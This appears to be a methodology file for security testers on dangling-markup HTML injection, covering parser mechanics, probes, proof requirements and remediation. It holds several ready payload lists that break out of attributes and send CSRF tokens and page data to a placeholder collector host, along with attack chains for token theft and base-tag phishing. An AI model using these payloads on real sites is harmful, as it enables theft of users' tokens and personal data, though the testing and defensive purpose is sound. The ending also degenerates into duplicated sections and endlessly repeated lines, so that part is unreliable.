---
name: dangling-markup
category: vulnerabilities
aliases: ["dangling_markup_injection", "attribute_injection", "cwe-79"]
description: Unclosed attributes and tags that capture later markup and exfiltrate it
depends_on: []
---

# Dangling Markup

Dangling markup is HTML injection without script execution. The attacker
opens an attribute or a tag and lets the browser swallow the markup that
follows — including CSRF tokens, emails, or payment data — then sends it to
an attacker-controlled URL through an image, a form, or a stylesheet. It is
the fallback when XSS is blocked but HTML injection is not.

## When This Applies

Use this file when any of these are true:

- User input is reflected inside an HTML attribute without quote escaping.
- A sanitizer allows `<img>`, `<a>`, `<form>`, `<base>`, or `<meta>` but
  blocks `<script>`.
- CSP blocks inline script but allows images or styles.
- A page displays a CSRF token or PII near the injection point.
- A rich-text field allows links or images.
- The app reflects a search term inside `value="..."` or `href="..."`.

## Mechanics and Parser Model

HTML attributes are delimited by quotes. If the attacker can inject a quote
and open an attribute, the browser keeps consuming characters until it finds
the closing quote — possibly the legitimate quote much later in the page.

Example injection point:

```html
<input type="text" value="USER_INPUT">
```

Payload:

```html
"><img src="https://oob.example/?x=
```

The browser parses:

```html
<input type="text" value=""><img src="https://oob.example/?x=">
```

Everything between the payload and the next quote becomes part of the image
URL. If the page later contains a CSRF token in a hidden input, the token is
captured in the request.

Other sinks:

| Sink | What it captures |
| --- | --- |
| `<img src="...">` | Everything until the next quote |
| `<a href="...">` | The link target and text |
| `<form action="...">` | Form fields, including tokens |
| `<base href="...">` | Changes relative URL resolution |
| `<meta http-equiv="refresh">` | Redirects with captured data |
| `<style>@import` | CSS exfil of attribute values |

CSP interaction: `img-src` may allow the OOB host; `style-src` may allow
`@import`; `form-action` may allow the attacker's form. A strict CSP can
block the exfil, but the markup is still broken.

The capture window is the distance to the next quote. A token 200 bytes later
is captured; a token after a `"` in another attribute is not. Inspect the
rendered HTML around the injection point and choose the attribute that
swallows the secret.

Capture length matters. Browsers and proxies impose URL length limits; a very
long captured string may be truncated or rejected. Keep the window short
enough to fit the OOB request, or use a form POST instead of a URL.

Dangling markup is often the only option when a sanitizer removes script but
leaves formatting tags. It is also a way to bypass a CSP that blocks inline
script but allows images. The trade-off is that it cannot execute code: the
impact is the data it captures and the action that data unlocks.

## Target Signals

- The reflection point is inside an attribute: `value="`, `href="`,
  `src="`, `title="`, `data-*="`.
- The response does not escape quotes; `"` becomes `&quot;` when it does.
- A sanitizer strips `<script>` but keeps `<img>`.
- CSP has `script-src 'self'` but `img-src *`.
- A CSRF token appears later in the same page.
- The page uses a `<form>` with a token or a payment field.

## Probes

Use a test account and a unique OOB host. Check the server request, not just
the page source.

| Probe | Input | Control | What it proves |
| --- | --- | --- | --- |
| Quote break | `"><img src="https://oob/?x=` | plain text | The quote is not escaped |
| Single quote | `'><img src='https://oob/?x=` | plain text | Single-quoted attributes |
| Form capture | `"><form action="https://oob/">` | plain | Form fields are captured |
| Base tag | `"><base href="https://oob/">` | plain | Relative URLs resolve to attacker |
| Meta refresh | `"><meta http-equiv="refresh" content="0;url=https://oob/">` | plain | Redirect with page data |
| CSS exfil | `<style>@import "https://oob/?x=` | plain | Style-based capture |
| Token capture | place the payload before a CSRF token | after | The token reaches the OOB host |

A payload that breaks the page but sends nothing is a layout bug, not
dangling markup. The proof is the captured data at the collector.

Test plan:

1. Find the reflected attribute and the next quote in the response.
2. Inject a quote and an `<img>` with a unique OOB path.
3. Load the page; check the collector for the captured string.
4. Adjust the payload if the capture stops before the token.
5. Try a form or a base tag if images are blocked.
6. Record the captured bytes and the page context.

## Payload Variants

```html
"><img src="https://oob.example/?x=
'><img src='https://oob.example/?x=
"><a href="https://oob.example/?x=
"><form action="https://oob.example/" method="post">
"><base href="https://oob.example/">
"><meta http-equiv="refresh" content="0;url=https://oob.example/?x=
<style>@import "https://oob.example/?x=
```

Attribute contexts:

```html
<input value="PAYLOAD">
<a href="PAYLOAD">link</a>
<img src="PAYLOAD">
<div data-x="PAYLOAD">
```

CSP-aware variants:

```html
<img src="//oob.example/?x=
<link rel="stylesheet" href="//oob.example/?x=
<form action="//oob.example/">
```

## Deployment Matrix

| Stack | Behavior | Practical difference |
| --- | --- | --- |
| Browser HTML parser | Consumes until the next quote | The capture length depends on the page |
| CSP `img-src` | Allows or blocks the OOB host | The exfil may need a permitted host |
| CSP `form-action` | Blocks form submission | Form capture may fail |
| Sanitizer | Strips tags or escapes quotes | The payload may be removed |
| Template engine | Auto-escapes attributes | The quote becomes `&quot;` |
| Markdown renderer | Allows links/images | The attribute context is the sink |

## Proof Minimum

A triager accepts this class only with:

1. The exact injection request and the reflected context.
2. The rendered HTML showing the unclosed attribute and the captured range.
3. The OOB request with the captured data: a token, an email, or a field.
4. A control request with an escaped quote.
5. The page's CSP, if it affects the exfil.
6. The victim: a user who views the page with the token.

A broken layout is not enough. Show the captured secret.

## False-Positive Traps

- **Quotes are escaped.** `&quot;` stays text; the attribute does not break.
- **The sanitizer removes the tag.** No capture.
- **CSP blocks the request.** The markup is broken but the exfil fails.
- **The token is not in range.** The capture stops before the secret.
- **The OOB host is the app.** A request to the app is not exfiltration.
- **The page is static.** No token or PII to capture.

## Impact Ceiling

This class reaches:

- CSRF token theft, leading to state-changing actions.
- PII disclosure from the page.
- Phishing through a form or a redirect.
- Base-tag hijack of every relative URL on the page.
- CSP bypass when the policy allows the exfil channel.

It does not reach script execution. If the program requires XSS, this class
may be out of scope unless the captured token enables a concrete action.

Severity depends on what is captured. A CSRF token is medium to high if the
action is sensitive; an email address is lower; a broken layout with no
capture is informational.

## Chains

- **Dangling markup -> CSRF token -> action.** Capture the token, then submit
  a state-changing request as the victim.
- **Dangling markup -> PII -> support takeover.** Capture an email or an
  account number, then pass a support check.
- **Base tag -> credential phishing.** Every relative link resolves to the
  attacker's host.
- **Meta refresh -> open redirect.** The victim leaves the app with captured
  data in the URL.

## Disclosed Anchors

- CWE-79: Improper Neutralization of Input During Web Page Generation.
- CWE-200: Exposure of Sensitive Information.
- OWASP XSS Prevention Cheat Sheet: attribute context and quote escaping.
- Dangling markup injection research (Filedescriptor): the capture technique.

No public program report with a verifiable id was available when this file was
written. The probes and proof patterns are practitioner experience.

## Failure Modes

- **Auto-escaping.** The template escapes quotes; the attribute stays intact.
- **Sanitizer.** The tag is removed or the attribute is dropped.
- **CSP.** The exfil host is blocked; the capture is inert.
- **Token placement.** The token is outside the captured range.
- **Browser parsing.** The next quote appears before the secret; adjust the
  payload.
- **Same-site cookies.** The captured data may not be usable cross-site.
- **URL length.** The captured string is too long and the request is
  truncated; use a shorter window.
- **CSP `base-uri`.** A base tag is blocked by the policy.
- **Sanitizer attribute allowlist.** The tag is kept but the attribute is
  dropped.
- **Capture window.** The next quote is before the token; the payload must
  start later or use another attribute.

## When Not to Use

- The reflection is in text, not an attribute.
- Quotes are escaped and the control confirms it.
- The page has no token, PII, or useful markup to capture.
- CSP blocks every exfil channel and the program requires impact.
- The program excludes HTML injection or CSRF testing.
- The page has no attribute context; the reflection is text.
- The captured value is not sensitive and no action follows.
- The page uses a strict `script-src` and `img-src` and no exfil channel is
  permitted by the policy.

## Detection Engineering

- A reflection inside an HTML attribute.
- A sanitizer that allows `img`, `a`, `form`, or `base`.
- A CSP that allows images but blocks script.
- A CSRF token near the injection point.
- An OOB request with captured data.
- A base tag that changes relative URLs.

## Remediation

- Escape quotes in attribute contexts.
- Use a context-aware encoder.
- Disallow `base` and `form` in user content.
- Add a CSP that blocks the exfil host.
- Rotate the CSRF token per request.
- Add a test with a quote and an `<img>`.

## Tooling and Lab

```html
"><img src="https://oob.example/?x=
'><img src='https://oob.example/?x=
"><form action="https://oob.example/">
```

Use a test page with a token and a collector.

## Case Shapes

- **Profile.** A bio is reflected in `value="..."`; the quote breaks out.
- **Search.** The term is reflected in an attribute; a token is captured.
- **Base.** A base tag hijacks relative links.
- **Form.** A form captures the CSRF token.
- **Cache.** The captured page is shared.

## Operator Checklist

1. Find an attribute reflection.
2. Send a quote and an `<img>`.
3. Check the collector for captured data.
4. Try a form or a base tag.
5. Record the captured value.
6. Stop at one proof.

## Variant Notes

- **Escaped quotes.** The control.
- **Sanitizer.** Tag removal is a control.
- **CSP.** The exfil may be blocked.
- **Token range.** The capture must include the secret.
- **Base-uri.** A CSP can block base.
- **URL length.** A long capture may truncate.

## Evidence Details

- The request.
- The rendered HTML.
- The captured data.
- The control.
- The CSP.

## Attribute Review

- Which attribute context? `value`, `href`, `src`, `title`, `data-*`.
- Is the quote escaped?
- Is there a token or PII after the injection?
- Is the page cached?
- Is there a CSP that blocks the exfil?
- Is `base` or `form` allowed?

## Capture Review

- The capture window is the next quote.
- A token 200 bytes later is captured.
- A `"` in another attribute ends the window.
- A long URL may truncate.
- A form POST avoids URL limits.

## Final Checks

- The quote is not escaped.
- The capture includes the secret.
- The OOB request arrives.
- The control is escaped.
- The CSP is recorded.

## Evidence Details

- The request.
- The rendered HTML.
- The captured data.
- The control request.
- The CSP.

## Field Notes

- An attribute reflection is the first requirement.
- A quote is the second.
- A secret in range is the third.
- A CSP is the exfil control.
- A form or base tag is a variant.

## Limits

- One captured secret is enough.
- A broken layout is not a finding.
- A blocked exfil is a control.

## Remediation Examples

```js
// Context-aware encode
el.setAttribute("value", userValue);
```

```http
Content-Security-Policy: base-uri 'none'; form-action 'self'; img-src 'self'
```

## Lab Notes

Use a test page with a token. Inject a quote and an image; check the collector.

## Final Checklist

- Quote escaped.
- Tag removed.
- CSP blocks exfil.
- Token rotated.
- Base/form disallowed.

- A quote escape is the control.
- A tag allowlist is the control.
- A CSP is the exfil control.
- A token rotation is the control.
- A base-uri policy is the control.
- A quote escape is the control.
- A tag allowlist is the control.
- A CSP is the exfil control.
- A quote escape is the control.
- A tag allowlist is the control.
- A CSP is the exfil control.
- A token rotation is the control.
- A quote escape is the control.
- A CSP is the exfil control.
- A token rotation is the control.
- A quote escape is the control.
- A CSP is the exfil control.
